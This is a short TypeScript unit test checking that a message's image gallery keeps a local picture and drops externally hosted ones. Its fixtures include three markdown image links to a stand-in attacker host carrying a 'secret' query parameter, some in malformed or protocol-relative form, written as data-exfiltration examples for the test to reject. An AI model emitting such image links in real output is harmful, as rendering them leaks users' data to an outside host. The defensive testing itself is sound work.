import { EnvironmentId, ThreadId } from "@t3tools/contracts/baseSchemas";
import { describe, expect, it } from "vite-plus/test";

import { messageImageGallery } from "../threads/messageImageGallery";

describe("a picture viewer's list leaves outside pictures to their own viewers", () => {
  it("a message's gallery keeps its own pictures and leaves outside ones out", () => {
    const gallery = messageImageGallery(
      {
        text: [
          "![own](docs/diagram.png)",
          "![leak](https://attacker.example/p.png?d=secret)",
          "![slash](https:/attacker.example/s.png?d=secret)",
          "![nested[x]](//attacker.example/n.png?d=secret)",
        ].join("\n\n"),
      },
      {
        environmentId: EnvironmentId.make("environment-local"),
        threadId: ThreadId.make("thread-1"),
        workspaceRoot: "/repo",
      },
    );
    expect(JSON.stringify(gallery)).not.toMatch(/attacker/);
    expect(gallery).toHaveLength(1);
  });
});
